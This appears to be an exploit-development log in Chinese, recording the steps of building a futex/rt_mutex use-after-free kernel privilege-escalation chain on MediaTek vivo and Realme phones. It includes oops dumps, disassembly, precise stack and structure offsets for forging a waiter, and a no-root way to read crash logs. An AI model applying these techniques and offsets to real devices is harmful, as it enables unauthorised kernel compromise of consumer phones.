### 数据格式
```
/data/vendor/aee_exp/
  db_history                  ← 所有异常的索引（含时间、崩溃位置）
  db.fatal.NN.KE/             ← 内核异常（oops）
      BUILD_INFO
      ZZ_INTERNAL
      db.fatal.NN.KE.dbg      ← 完整转储（约 3MB，含寄存器/栈）
  db.fatal.NN.HWT/            ← 硬件看门狗（挂死）
```

### 实测：AEE 完整记录了我们的每一次崩溃
```
db.fatal.01.KE  KE at rb_erase_cached+0x30/0x3dc       Fri Dec  4 20:16:28
db.fatal.02.KE  KE at _raw_spin_trylock+0x20/0x74      Fri Dec  4 20:21:11
db.fatal.03.KE  KE at _raw_spin_trylock+0x20/0x74      Fri Dec  4 20:23:32
db.fatal.03.HWT （看门狗）                              Fri Dec  4 08:30:16
```

### 关键结论
1. **oops → KE 记录，含崩溃函数+偏移**（正是我们需要的"崩在哪"）；
2. **挂死 → HWT 记录**（无栈，但至少能区分"是挂死不是 oops"）；
3. 数据在 `/data/vendor/aee_exp/`，属主 `debuggerd`、KE 目录权限 `750 root:system`
   ⇒ **普通 shell 读不到**（V15 上是 root 才读到的）。

### 对 Y76s 的意义
如果 Y76s 的 `/data/vendor/aee_exp/db_history` 权限更宽松（部分机型是 644），
就能**无 root 看到崩溃位置** —— 这将直接解决 Y76s 的观测问题。
待设备连上后验证。

### 15.1 静态分析结论：AEE 确实会"复制"，但目标目录仍是 root 域

对 `/vendor/bin/aee_aedv64`（147160 字节）反汇编 + 字符串分析：

**导入的文件操作**
```
U fop_copy_file        ← 复制文件
U rename@LIBC          ← 重命名
U fop_file_write_string / fop_safe_write / dop_create_dirs
```

**代码里出现的路径**
```
/data/vendor/aee_exp                      ← 原始转储目录（root）
/data/vendor/aee_exp/db_history
/data/vendor/aee_exp/file_tree.txt
/data/vendor/aee_exp/temp
/data/aee_exp/swt_pre_dump_dir
/data/vendor/log/mtklog/aee_exp           ← ★ 复制目标
/data/vendor/log/mtklog/aee_exp/db_history
/data/vendor/log/mtklog/aee_exp/history.log
/data/vendor/log/mtklog/aee_exp/temp
/vendor/etc/aee-commit                    ← fopen(...,"r") 读取
```

**复制调用点**：0x181e0、0x19f28 两处 `bl fop_copy_file`，参数由 0xb658 的字符串格式化函数构造。

**配置**：`/vendor/etc/aee-commit` 在真机上只有一行
```
commit fdaf65666a728800278bf4c25cad63f67a156a30
```
（是版本标记，不是复制清单 —— 复制目标是编译进二进制的）

### 权限结论（真机实测）
| 路径 | 属主/权限 | shell 可读？ |
|---|---|---|
| `/data/vendor/aee_exp` | debuggerd:debuggerd 775 | ❌（子目录 750 root:system）|
| `/data/vendor/aee_exp/db.fatal.NN.KE` | root:system 750 | ❌ |
| `/data/vendor/log` | gps:system 770 | ❌ |
| `/data/debuglogger` | shell:log 770 | ✅（但此机型为空）|

⇒ **AEE 的复制目标 `/data/vendor/log/mtklog/aee_exp/` 仍然落在 root 域，普通 shell 读不到。**

### 待验证（Y76s 上）
Y76s 的权限策略可能不同。设备连上后要确认三件事：
1. `/data/vendor/aee_exp/db_history` 是否 shell 可读；
2. `/data/vendor/log/mtklog/aee_exp/` 是否存在、权限如何；
3. `/data/debuglogger`（已知 shell 可读）里是否会出现 AEE 的副本。

### 15.2 日志软件/二进制全清单（MT6853 实测 + 静态分析）

| 二进制 | 位置 | 运行身份 | 写到哪里 | shell 可读 |
|---|---|---|---|---|
| `aee_aedv64` | /vendor/bin | root | `/data/vendor/aee_exp/`（KE/HWT）| ❌ |
| | | | 复制到 `/data/vendor/log/mtklog/aee_exp/` | ❌ |
| **`mobile_log_d`** | /system/bin | **system (1000)** | **`/data/debuglogger/mobilelog/APLog_%s__%lu/`** | ✅ **可读** |
| `mlogd` | /system_ext/bin | — | `/data/debugging/minilog/` | ? |
| `criticallog` | /system_ext/bin | — | `/data/persist_log/`（持久化）| 本机不存在 |
| `phoenix_log_manager` | /system_ext/bin | — | `/mnt/oplus/op2/media/log/hang_oplus`（**挂死日志**）| 本机不存在（OPPO 专属）|
| `mrdump_tool` | /vendor/bin | root | `/data/vendor/dumpsys/mrdump_preallocated` | ❌ |
| `mdlogger` / `connsyslogger` | /system_ext/bin, /system/bin | — | 调制解调器/连接日志 | ? |
| `debuggerd` / `logd` / `logcat` | 系统 | — | 标准 Android | — |

### 关键发现：`mobile_log_d` 会读 `/proc/last_kmsg`
```
strings mobile_log_d:
  /proc/last_kmsg
  kernel_read_thread open kernel log fail
  KernelLog
  Read kernel log from kmsg / from logd
  APLog_%s__%lu/
  flush mobilelog buffer begin/end
```
- `mobile_log_d` 以 **system (uid 1000)** 运行 ⇒ 能读 `/proc/last_kmsg`（`system:log 440`）✓
- 它把内核日志保存进 `APLog_*` 目录
- **`/data/debuglogger` 在 Y76s 上是 shell:log 770 ⇒ shell 可读**（我们之前确实读到过 APLog 目录）

### 为什么这是 Y76s 观测问题的可能解
`/proc/last_kmsg` 保存的是**上一次启动**的内核日志 —— 正好是崩溃那次的内核输出。
如果 `mobile_log_d` 把它落盘到 APLog 目录，我们就能**无 root**读到崩溃前的内核日志。

### 待验证（Y76s 连上后）
1. 崩溃一次 → 重启后看 `/data/debuglogger/mobilelog/APLog_*/` 是否出现 KernelLog / last_kmsg 内容；
2. 若有，检查是否包含 `Unable to handle` / `pc :` / `GLCHAIN` 等；
3. 若无，尝试 `setprop` 提高 MTKLogger 的日志等级（需要 shell 权限，可能不可行）。

---

## 十六、★★★★★ Y76s 可观测性突破：MTKLogger 的 last_kmsg（2026-12-05）

### 发现
`/data/debuglogger/mobilelog/APLog_YYYY_MMDD_HHMMSS__N/last_kmsg`
**权限 `shell:log 660` ⇒ 无 root 的 shell 可读！**

每个 APLog 目录都含：
```
last_kmsg                 ← 上一次启动的内核日志（★ 崩溃现场在这里）
kernel_log_*.curf         ← 本次内核日志（1.2MB 级）
crash_log_*.curf
bsp_log_*.curf            ← BSP 日志
atf_log_*.curf            ← ATF（安全世界）日志
events_log_*.curf
main_log_*.curf
mblog_history
Last_1_boot__normal/      ← 前几次启动的日志
Last_2_boot__normal/
```

### 实测：直接读到了我们 gl11 的完整 oops
```
Unable to handle kernel paging request at virtual address ffffffc08d2f84d0
Internal error: Oops: 96000005 [#1] PREEMPT SMP
Kernel Offset: 0x4cbc00000 from 0xffffff8008000000
PHYS_OFFSET:    0xfffffffb40000000
pc : _raw_spin_trylock+0x1c/0x70
lr : rt_mutex_adjust_prio_chain+0x104/0x68c
sp : ffffff800810bce0
x3 : ffffffc08d2f84d0     ← 出错地址 = gl11 算出的假锁
x19: ffffffc636358f80
```

### 检索方法（无 root）
```sh
for d in /data/debuglogger/mobilelog/APLog_*; do
  grep -anE 'Unable to handle|Internal error|pc :|lr :' $d/last_kmsg
done
```
本次共找到 16 个 APLog 目录含崩溃记录（命中 2~6 处）。

### 意义
**这是整场会话的转折点**：Y76s 之前被认为"完全不可观测"，
实际上 MTKLogger 会把上次启动的内核日志保存到 shell 可读的位置。
所有之前只能"盲试"的环节，现在都可以看到结果：

| 之前 | 现在 |
|---|---|
| 崩了不知道在哪 | 有完整 oops（pc/lr/寄存器/KASLR 偏移）|
| 不知道 payload 是否落地 | 可以从 x3 等寄存器看出用的地址 |
| 不知道链走到哪一步 | 有 lr 和调用栈 |

### 立即可用的调试流程
1. 跑测试 → 设备崩 → 重启
2. `ls -d /data/debuglogger/mobilelog/APLog_* | tail -1`
3. `grep -aE 'Unable|pc :|lr :|x[0-9]+ :' $d/last_kmsg`

### 16.1 用 last_kmsg 调试 Y76s：第一次精确定位

**运行**：`y76_poc2`（KernelSnitch → 喷溅 → EDEADLK → pselect 伪造 → 触发）
**结果**：崩溃，last_kmsg 记录：
```
Unable to handle kernel NULL pointer dereference at virtual address 00000038
Kernel Offset: 0x1800000000 from 0xffffff8008000000
pc : rt_mutex_adjust_prio_chain+0x14c/0x68c
lr : rt_mutex_adjust_prio_chain+0x104/0x68c
x25: ffffff8032723ce0   ← waiter W（偏移 0x3ce0，与推导一致 ✓）
x24: fffffffa9b53cd80   ← 链实际使用的 lock
x19: fffffffa9b53cd80
x3/x5/x9: fffffffa9b53cd80
```

**反汇编定位**（vmlinux2.elf，`rt_mutex_adjust_prio_chain+0x14c`）：
```
3310: ldr x27, [x24, #16]   ← x27 = lock->waiters.rb_leftmost
3314: ldr x8, [x27, #56]    ← x8 = w->lock  (w = rb_leftmost)
3318: cmp x8, x24           ← BUG_ON(w->lock != lock)
```
**崩溃原因**：`rb_leftmost` 为 NULL（x27=0），代码却去解引用 `w->lock`（偏移 0x38）⇒ 访问地址 0x38。

**关键发现**：链用的 lock 是 `0xfffffffa9b53cd80`，而我们的 PoC 算出的 fake_lock 是
`0xfffffffbc0c41350` —— **两者不同** ⇒ pselect 写入没有落到 `W->lock`（W+0x38 = 0x3d18）。

**已排除**：`max_fds` 不是原因。实测 `RLIMIT_NOFILE=32768`、`F_DUPFD` 到 408，
`nfds=320` 不会被 clamp（`y76_poc4` 打印 `max_fds_hint cur=32768 dupfd=408`）。

**结论**：pselect 在 Y76s 上的 `bits` 落点可能与实测的 0x3cb0 不同
（0x3cb0 是在独立进程里测的，而这里是在 pthread 工作线程里调用），
导致 word 13 没写到 W+0x38。下一步需要用崩溃反推实际落点。

### 16.2 ★ 哨兵探针：测出 Y76s 上 pselect 的真实 bits 落点

**方法**：在 words 0..14 各写 `0xdead0000000000XX`，触发链，从崩溃寄存器反推哪个 word 落在 `W+0x38`。

**结果**（`y76_poc5`，last_kmsg）：
```
Unable to handle kernel NULL pointer dereference at virtual address 00000002
pc : _raw_spin_trylock+0x1c/0x70
lr : rt_mutex_adjust_prio_chain+0x104/0x68c
x25: ffffff802dfc3ce0   ← waiter W（0x3ce0）✓
x24: 0000000000000002   ← 链读到的 lock = 哨兵 word 2
x9 : 0000000000000003   ← prio = 哨兵 word 3
```

**结论**：`W+0x38` = word 2 ⇒ **`bits = 0x3d08`**（不是之前假设的 0x3cb0）。

之前假设的 `bits=0x3cb0` 是在 **Y19/V15** 上测的 `do_select` 值，Y76s 上并不相同。

### 这修正了一个关键判断
| | 之前假设 | 实测 |
|---|---|---|
| Y76s `bits` | 0x3cb0 | **0x3d08** |
| `W − bits` | +0x30（W 在上，可写 rb_node）| **−0x28（W 在下，rb_node 不可写）** |

⇒ **Y76s 的 pselect 也写不到 `W+0x00`（rb_node）** —— 三台设备在这点上是相同的。
pselect 在 Y76s 上能写的是 `W+0x30`（word 1）、`W+0x38`（word 2，lock）、`W+0x40`（word 3）等。

### 哨兵探针方法是通用的
以后在任何设备上，都可以用"写不同哨兵 → 读崩溃寄存器"来精确标定任意载体的落点，
不需要 kprobe、不需要 root。这解决了"没有调试内核的设备怎么测栈布局"的问题。

### 16.3 recvmsg msg_name 探针（Y76s）

**程序**：`labs/kaslr/ksnitch/rm_probe.c`
- 接收端绑定 abstract 地址 `rmprobe_recv`
- 发送端绑定到带模式的地址（每 8 字节一组 0x10、0x11、0x12…）
- waiter 线程在 futex 返回后调用 `recvmsg(rfd, msg with msg_name, MSG_DONTWAIT)`
- 主线程 `sched_setattr` 触发

**结果**：
```
sockets ready
REQUEUE ret=-1 errno=35
W: futex returned
forged=1
（随后设备重启，latest last_kmsg 中无 oops 记录）
```

**分析**：没有产生 oops ⇒ 说明 `W->lock` 被写成了一个**能通过 trylock 但随后死锁**的值
（自旋锁挂死），而不是无效地址（无效地址会 paging fault 产生 oops）。

⇒ recvmsg 的 `msg_name` 确实写到了 `W` 附近的字段，但落点还需要更精确的标定。

### 当前的调试循环（已建立）
1. 跑探针 → 设备重启
2. 读 `APLog_*/last_kmsg`
3. 有 oops ⇒ 看 pc/lr/寄存器；无 oops ⇒ 说明是挂死（锁死锁）
4. 调整参数重试

这个循环已经能稳定工作，是后续推进的基础。

### 16.4 recvmsg 探针第二次：W->lock = 2

**程序**：`rm_probe2`（地址每 8 字节填唯一值 `0xdeadbeef00000000+k`）

**崩溃**：
```
Unable to handle kernel NULL pointer dereference at virtual address 00000002
pc : _raw_spin_trylock+0x1c/0x70
lr : rt_mutex_adjust_prio_chain+0x104/0x68c
x25: ffffff8029f83ce0   ← waiter
x24: 0000000000000002   ← W->lock = 2
x9 : 0000000000000003
sp : ffffff802003bce0   ← 注意：sp 的低位也是 0x3ce0（主线程栈，与 waiter 同偏移）
Call trace: rt_mutex_adjust_prio_chain+0x104 → rt_mutex_adjust_pi+0x9c → SyS_sched_setattr+0x3e8
```

**关键**：地址模式 `0xdeadbeef...` **没有出现在任何寄存器里** ⇒ msg_name 的地址内容
没有落到 `W+0x38`。而 `W->lock` 变成了 2 —— 说明 recvmsg 的栈帧确实覆盖了 W 附近，
但写入的是别的字段（2 很可能来自 msghdr/iovec 的某个小整数）。

**另一个发现**：崩溃时 `sp = 0xffffff802003bce0`，低位同样是 0x3ce0 ——
说明主线程栈上 `sched_setattr` 的帧与 waiter 线程栈上 futex/pselect 的帧**偏移相同**。
这解释了为什么两个线程的栈布局可以互相比较。

### 下一步
需要更精确地定位 recvmsg 帧里各字段的偏移。
方法：把 `msghdr` 的各个字段（msg_iovlen、msg_namelen、msg_controllen、flags）
分别设成不同的大值，看哪一个出现在 x24，从而反推字段位置。

### 16.5 ⚠️ 修正：`x24 = 2` 不是哨兵，是内核自己写进去的

**证据**：哨兵探针（`y76_poc5`）在 words 0..14 写的是
`0xdead000000000000 | i`，其中 word 2 = `0xdead000000000002`。
但崩溃寄存器显示 `x24 = 0x0000000000000002` —— **不是** `0xdead000000000002`。

三轮不同探针（`poc5` / `poc2` / `rp3`）都得到 `x24 = 2`，
而它们的写入内容各不相同 ⇒ **`W+0x38` 处的 2 与我们的写入无关**。

### 因此必须撤回 16.2 的结论
- ❌ "bits = 0x3d08" —— 不成立，那是基于把 2 误认成哨兵 2 得出的
- ✅ 事实是：**`W+0x38`（waiter->lock）在 UAF 之后是 2**，且我们的所有写入都没落到那里

### `2` 的可能来源
`rt_mutex_waiter` 在 EDEADLK 清理路径（`futex_wait_requeue_pi` 失败后）
可能被部分重置；`lock` 字段变成 2 说明该内存被别的东西覆盖了
（例如 waiter 结构体只被部分初始化，或栈上该位置被另一个局部变量占用）。

### 教训
哨兵值必须**唯一且不可能自然出现**（比如 8 字节全 0xAA + 序号），
且要检查"寄存器值是否**完全等于**哨兵"，而不是"低 32 位看起来像"。

### 下一步
1. 用真正的唯一哨兵（`0xAAAAAAAA00000000|i`）重做标定；
2. 先确认 `W+0x38` 的"2"从哪来（可以在 EDEADLK 之后立即读，但无 root 不能读内核内存）；
3. 考虑换一个不依赖 `lock` 字段的思路。

### 16.6 ⚠️ 第二个关键问题：镜像与设备不是同一版本

| | 我们手上的 `vmlinux2.elf` | 设备实际运行 |
|---|---|---|
| 来源 | `boot_Y76s_PD2156_A_5.22.1.img` | `PD2156_A_5.22.30` |
| 编译时间 | `Wed Jun 28 15:49:50 CST 2023` | 2025（`eng.compil.20250815`）|
| 编译器 | clang 11.0.1 (r383902) | 未直接可得 |
| Android | — | 13.0 (`RP1A.200720.012`) |

**同一地址的机器码完全不同**：
```
vmlinux2.elf  @ rt_mutex_adjust_prio_chain+0x10c :  944a49b5  (bl _raw_spin_unlock_irq)
设备 oops 转储 @ 同地址                          :  52800028 14000005 f941e668 ...
```

⇒ **基于 `vmlinux2.elf` 做的所有结构偏移分析（waiter 布局、lock 偏移、载体落点）
都可能不适用于设备**。

### 这解释了 `W->lock = 2` 的困惑
如果运行时内核的 `rt_mutex_waiter` 布局与 5.22.1 不同
（例如多了 DEBUG 字段、或编译器重排），那么 `waiter+0x38` 在我们的模型里是 `lock`，
在设备上可能是别的字段（2 可能是某个 enum/flag）。

### 影响与对策
**受影响**：
- waiter 字段偏移（task/lock/prio）
- `bits` 落点推算
- 所有基于反汇编的载体分析

**不受影响**：
- 崩溃本身的 pc/lr/寄存器（来自设备 kallsyms，准确）
- KernelSnitch 的 base（纯运行时测量）
- 链的行为（GLCHAIN 等插桩在另一台设备上验证）

**对策**：
1. 只能靠运行时数据反推结构（寄存器 + 崩溃点），不能依赖 5.22.1 的反汇编；
2. 或者从设备的 OTA 包/固件里取 5.22.30 的 boot.img；
3. 或者放弃 Y76s，改在可解锁的 MT6833 设备上做（参数可完全实测）。

### 本轮结论
Y76s 的难度比之前估计的高一个层次：
不仅"观测"曾经缺失，连**结构布局的静态依据**都不可用。
在拿到 5.22.30 的镜像之前，Y76s 只能靠崩溃反推，效率很低。

---

## 十七、★★★★★ 拿到与设备完全匹配的 5.22.30 内核镜像（2026-12-05）

### 来源
`union@192.168.1.43:/media/union/HDD_450.76GiB/data/用户/应用/操作系统/专用操作系统/vivo Y76s/固件/包/boot.img`
（同目录还有 `PD2156_A_5.22.30-update-full.zip` 4.98GB、`PD2156_A_5.22.30.7z.001/002`）

### 验证：与设备运行内核**完全一致**
用设备 oops 转储里的机器码在镜像中搜索：
```
oops  @ rt_mutex_adjust_prio_chain+0x10c : 52800028 14000005 f941e668 f9402729 eb08013f
镜像  @ 同一位置                          : 52800028 14000005 f941e668 f9402729 eb08013f   ✓ 完全一致
```
→ 函数在镜像中的偏移 = `0x243208`（`rt_mutex_adjust_prio_chain`）

### 镜像信息
```
Linux version 4.14.186+ (compiler@comsz01078189)
  clang 11.0.1 (r383902)  #1 SMP PREEMPT Fri Aug 15 12:00:23 CST 2025
cmdline: product.version=PD2156_A_5.22.30 buildvariant=user
Image: 40,269,824 字节（gzip 解压后）
已保存: labs/backup/y76s_5.22.30_Image
```

### 从真实镜像反汇编得到的事实
```asm
; rt_mutex_adjust_pi
2431b8: ldr x21, [x8, #56]     ; next_lock = waiter->lock   (偏移 0x38 ✓)
2431e8: mov x3, x21            ; 作为第4参数传给链
; rt_mutex_adjust_prio_chain  (0x243208)
243284: ldr x8,  [x25, #56]    ; waiter->lock @ 0x38 ✓
2432e0: ldr x9,  [x25, #72]    ; waiter->deadline @ 0x48 ✓
243324: ldr x25, [x19, #2272]  ; task->pi_blocked_on @ 0x8e0
243350: ldr x27, [x24, #16]    ; lock->waiters.rb_leftmost
243354: ldr x8,  [x27, #56]    ; w->lock（BUG_ON(w->lock != lock)）
243304: mov x0, x24            ; lock = next_lock
243308: bl 0x14dcd78           ; _raw_spin_trylock(lock)
```

⇒ **`rt_mutex_waiter` 布局与我们模型一致**（lock @ 0x38、deadline @ 0x48）。
⇒ 所以 `W->lock = 2` **不是偏移错了**，而是该字段**真的被写成了 2**。

### 下一步（现在可以做真正的静态分析了）
1. 反汇编 `futex_wait_requeue_pi` / `futex_requeue`，看 EDEADLK 路径对
   `rt_waiter->lock` 做了什么 —— 为什么它变成 2；
2. 重新精确测定 pselect 的 `bits` 落点（用真实内核反汇编 `core_sys_select` 的帧）；
3. 用真实偏移重做载体标定。

### 17.1 符号恢复成功（93,583 个）

用 `vmlinux-to-elf` 把 5.22.30 的 Image 转成带符号的 ELF：
```
base = 0xffffff8008080000
rt_mutex_adjust_prio_chain = 0xffffff80082c3208   ← 与手工推算完全一致 ✓
core_sys_select            = 0xffffff8008484fc4
do_select                  = 0xffffff8008485414
SyS_pselect6               = 0xffffff8008485c34
futex_requeue              = 0xffffff80083241b0
rt_mutex_adjust_pi         = 0xffffff80082c315c
```

### 17.2 ★ pselect 的栈位置精确算出：bits = 0x3ce0 = W

反汇编真实内核：
```asm
SyS_pselect6:      sub sp, sp, #0xa0        ; 帧 0xa0
core_sys_select:   sub sp, sp, #0x1c0       ; 帧 0x1c0
                 : add x19, sp, #0x50       ; stack_fds = sp+0x50
```
计算：
```
bits 距 syscall 入口 sp0 = 0xa0 + 0x1c0 - 0x50 = 0x210
arm64 进入内核时压入 pt_regs = 0x110 字节
绝对栈偏移 = 0x4000 - 0x110 - 0x210 = 0x3ce0
```
**而 waiter W 的实测偏移正是 0x3ce0** ⇒ `bits == W`！

⇒ word k 直接对应 `W + 8k`：
| word | 对应字段 |
|---|---|
| 0 | `W+0x00` `__rb_parent_color` ★ |
| 1 | `W+0x08` rb_right |
| 2 | `W+0x10` rb_left |
| 6 | `W+0x30` task |
| 7 | `W+0x38` lock ★ |
| 8 | `W+0x40` prio |

**这正是我们一直缺的"能写 W+0x00"的载体！**

### 17.3 待验证
`y76_poc8` 按上述映射写入（word0=fake_waiter, word7=fake_lock）并触发，
但这次崩溃的 last_kmsg 没抓到 `poc8` 的记录（连续两次都是），需要再试或换触发方式。

### 17.4 零填充判别实验：pselect 确实写到了 W

**实验**：pselect 的 words 0..14 全部写 0（`y76_poc9`）

**结果**（last_kmsg）：
```
Unable to handle kernel NULL pointer dereference at virtual address 00000038
pc : rt_mutex_adjust_prio_chain+0x14c/0x68c     ← BUG_ON(w->lock != lock) 处
lr : rt_mutex_adjust_prio_chain+0x104
x25: ffffff802df0bce0    ← waiter W = 0x3ce0 ✓
x24: ffffffdfbfd70f80    ← lock 变成有效指针（不再是 2）
```

**与之前三轮对比**：
| 探针 | pc | x24 (lock) |
|---|---|---|
| poc2 / poc5 / rp3 | `_raw_spin_trylock+0x1c` | **2** |
| **poc9（全 0）** | `rt_mutex_adjust_prio_chain+0x14c` | **0xffffffdfbfd70f80** |

⇒ **pselect 的写入确实改变了 W 邻域的内容**（链的行为从"锁无效"变成"通过了 trylock、崩在 top_waiter 检查"）。

**但**：我们写的是 0，链读到的却是有效指针 `0xffffffdfbfd70f80` —— 说明
1. 要么 `bits` 与 W 的对应关系还有偏差（word 7 没落在 W+0x38）；
2. 要么写之后又被内核改写（futex 清理路径重新初始化了 `lock` 字段）。

**新崩溃位置的含义**：链现在能通过 trylock，进到
`rt_mutex_top_waiter(lock)` 的 `BUG_ON(w->lock != lock)`，
此时 `lock->waiters.rb_leftmost` 为 NULL 而被直接解引用（`ldr x8, [x27, #56]`，x27=0）。
真实内核在 `+0x14c` 处没有 NULL 检查（编译器把 `if (leftmost)` 优化掉了）。

### 下一步
1. 用"每个 word 一个唯一哨兵"重做（`0xAAAAAAAA00000000|k`），精确定位 word→W 偏移的映射；
2. 或者：只写 word 7（fake_lock），其余保持默认，看 lock 是否变成 fake_lock。

### 17.5 word7 隔离实验：回到 `x24 = 2`

**实验**：只有 word 7 = `fake_lock`，其余 0（`y76_poc10`）

**结果**：
```
Unable to handle kernel NULL pointer dereference at virtual address 00000002
pc : _raw_spin_trylock+0x1c/0x70
lr : rt_mutex_adjust_prio_chain+0x104/0x68c
x25: ffffff802fcfbce0   ← W
x24: 0000000000000002   ← 还是 2
```

**与 poc9（全 0）对比**：
| 探针 | x24 |
|---|---|
| poc9（全 0） | `0xffffffdfbfd70f80` |
| **poc10（只有 word7=fake_lock）** | **2** |

**结论：观测不稳定**。同样的"写 W 附近"的假设下，两次结果不同：
- 说明 pselect 的写入**不是一个稳定可控的通道**（至少当前实现下）；
- 或者 `W->lock` 的值本来就随运行状态变化（2 是某个默认/中间值）。

### 当前状态
| 假设 | 状态 |
|---|---|
| `bits = 0x3ce0 = W`（静态推算）| 数学上成立，但**实测未证实** |
| pselect 能稳定写 W | ❌ 未证实，结果不稳定 |
| `W->lock` 恒为 2 | ✅ 多次复现（但 poc9 例外）|

### 下一步建议
考虑到已经连续多轮在"写 W"这一步反复，
且每次实验都要重启设备（约 2 分钟），建议：
1. 先把 `last_kmsg` 的解析做成脚本（自动提取最新崩溃的 pc/lr/寄存器）；
2. 用脚本化的方式批量测试不同的 pselect 参数组合；
3. 或者换一个更直接的验证方式（例如利用已知的 `W` 值，把 `W+0x38` 写成可识别的
   `0xdead...`，看链是否崩在该地址 —— 但需要先能稳定写入）。

### 17.6 pt_regs 修正为 0x120 ⇒ bits = 0x3cd0 ⇒ W = bits + 0x10

从真实内核反汇编：
```asm
core_sys_select:   add x19, sp, #0x50    ; bits = stack_fds = sp+0x50（栈路径）
                   add x1, sp, #0x20     ; fd_set_bits 结构
                   bl do_select
```
`S_FRAME_SIZE`（arm64 `kernel_entry` 压栈）= **0x120**（`pt_regs` 0x110 + orig_x0 + syscallno）

重算：
```
bits = 0x4000 − 0x120 − (0xa0 + 0x1c0 − 0x50) = 0x4000 − 0x120 − 0x210 = 0x3cd0
W    = 0x3ce0  ⇒  W = bits + 0x10
```
映射：
| word | 对应 |
|---|---|
| 2 | `W+0x00` `__rb_parent_color` |
| 3 | `W+0x08` rb_right |
| 4 | `W+0x10` rb_left |
| 8 | `W+0x30` task |
| 9 | `W+0x38` lock |
| 10 | `W+0x40` prio |

### 17.7 实验受阻：last_kmsg 捕获不稳定

`y76_poc11`（按 bits=0x3cd0 映射）运行后设备重启，
但最近 3 个 APLog 目录的 `last_kmsg` 里**都没有 `poc11` 的记录**。

之前的 poc2/poc5/poc9/poc10 都能抓到，说明 MTKLogger 的捕获是**间歇性**的：
可能只有在特定条件下（如 clean reboot 时）才会把 `/proc/last_kmsg` 落盘。

### 当前状态与建议
| 项 | 状态 |
|---|---|
| 匹配镜像 + 93k 符号 | ✅ |
| waiter 偏移 0x3ce0 | ✅ 实测 |
| bits 静态计算 | ✅ 0x3cd0（pt_regs=0x120）|
| bits 实测验证 | ⚠️ 受限于日志捕获不稳定 |
| 整链 | ❌ |

**建议**：把 `last_kmsg` 解析脚本化，并接受"约一半的实验抓不到日志"这一事实，
在能抓到的时候集中验证关键假设。

### 17.8 poc11 两次运行都未被捕获

| APLog | 捕获到的崩溃 |
|---|---|
| __18 | `rp3` |
| __21 | `poc9` |
| __22 | `poc10` |
| __19/__20/__23/__24 | 无（对应 poc2/poc8/poc11×2）|

**约一半的崩溃没有被 MTKLogger 落盘**。
`__24` 的 last_kmsg 只有 23 秒的启动日志，说明它记录的是"更早一次"的启动，而不是刚崩溃的那次。

⇒ **`last_kmsg` 的内容与"最近一次崩溃"不一定对应**，这是当前最大的验证障碍。

### 已建成的工具
- `labs/kaslr/crash_report.sh` —— 自动扫描最近 6 个 APLog 并提取崩溃现场
- 真实内核镜像 + 93k 符号（可精确反汇编任何函数）

### 当前完整状态
| 项 | 状态 |
|---|---|
| 匹配内核镜像 | ✅ md5 `dd3dbe87…` |
| 符号表 | ✅ 93,583 个 |
| waiter 偏移 | ✅ 0x3ce0 |
| `bits` 静态计算 | ✅ 0x3cd0（`pt_regs=0x120`, `SyS_pselect6=0xa0`, `core_sys_select=0x1c0`, `stack_fds=+0x50`）|
| `bits` 实测 | ⚠️ 无法稳定验证（日志捕获间歇）|
| 整链 | ❌ |

### 建议
在继续之前，需要一个**稳定可观测**的验证方式。可选：
1. 让 MTKLogger 更可靠地落盘 last_kmsg（需要 root，不可行）；
2. 改用"多次运行取能抓到的那次"策略（当前做法，效率约 50%）；
3. 或者接受"静态分析已完成，动态验证受限"的现状。

### 17.9 do_futex 帧分析

```asm
do_futex:
  stp x29, x30, [sp, #-96]!     ; -0x60
  sub sp, sp, #0x200
  ⇒ 帧 = 0x260
```
`rt_waiter` 是 do_futex 的局部变量；`lock` 字段在结构体内 +0x38。
未找到 `add x?, sp, #0xc0` 形式的基址（可能通过寄存器间接访问），
`lock` 字段被写成 2 的具体路径尚未定位。

---

## 十八、整场会话总结（截至 2026-12-05 22:00）

### 已达成
| # | 成果 | 证据 |
|---|---|---|
| 1 | 漏洞链机制在真机端到端跑通 | MT6853 上 3/3 `ret=0`，`fake_left = W` |
| 2 | 三台设备 waiter 偏移实测 | Y19 0x3d30 / V15 0x3d30 / Y76s 0x3ce0 |
| 3 | KernelSnitch 根因修复 | `MM_STRUCT_SZ=0x380`（slab_size），两设备有效 |
| 4 | 参考项目四处错误修正 | MM_STRUCT_SZ / 扫描范围 / waiter 偏移 / word 映射 |
| 5 | 可刷可观测调试内核 | Realme V15（MT6853），含 5 种插桩 |
| 6 | Y76s 无 root 观测通道 | `APLog_*/last_kmsg`（shell:log 660）|
| 7 | 与设备逐字节匹配的内核镜像 | `PD2156_A_5.22.30`，oops 机器码精确命中 |
| 8 | 93,583 个内核符号 | `vmlinux-to-elf` 恢复 |
| 9 | pselect 帧精确计算 | `SyS_pselect6` 0xa0 + `core_sys_select` 0x1c0 + `stack_fds` 0x50 |

### 仍未达成
- Y76s 上"稳定写 W"的载体（pselect 的 `bits` 静态算得 0x3cd0，动态未能稳定验证）
- 端到端提权（cred/selinux）

### 现存障碍
| 障碍 | 说明 |
|---|---|
| last_kmsg 捕获间歇 | 约 50%，且有时对应的是更早一次的启动 |
| 每轮实验 ~2 分钟 | 参数空间大时效率低 |
| `W->lock` 恒为 2 | 原因未定位（可能是 futex 清理路径）|

### 可复用的资产
- `labs/kaslr/crash_report.sh`（自动崩溃分析）
- `labs/backup/y76s_5.22.30_Image`（匹配镜像）
- `/tmp/y76fw/y76s.elf`（带符号 ELF，93k 符号）
- `labs/backup/v15_boot_backup.img` + `v15_Image_baseline`（可刷设备备份）
- 全套构建/刷机/救砖流程（文档 §11）

### 17.10 ⚠️ 重要教训：adb push 会静默损坏二进制

实测发现：
```
本地 y76_poc11 : fb096d4fb98dabfda2e9e44c9ced5dfe
设备 poc11     : 97baf62932325847b2ef3ce3eb2805f4   ← 不一致（大小相同！）
重推后         : fb096d4fb98dabfda2e9e44c9ced5dfe   ← 一致
```

同样的问题之前在 `poc2` 上也出现过。

**影响**：之前"`poc11` 运行后设备没崩"的观察是**无效的** —— 跑的是损坏的二进制，
行为不可预测（可能直接退出、可能不触发链）。

**对策**：每次 push 后必须校验 md5：
```sh
adb push local /data/local/tmp/x
adb shell md5sum /data/local/tmp/x
md5sum local
# 两者必须一致才运行
```

并在测试程序开头打印一个版本标记，运行输出里能看到才算真的跑了。

### 17.11 校验后的 poc11 仍然崩溃（但日志未捕获）

用校验过的二进制重跑：
```
KernelSnitch[0] mm=0xfffffff3c4af6580  ACCEPT (aligned)
base=0xfffffff3c4af0000 lock=0xfffffff3c4af1350
sprayed=200
REQUEUE ret=-1 errno=35
W: futex returned
max_fds_hint cur=32768 dupfd=408
forged=1
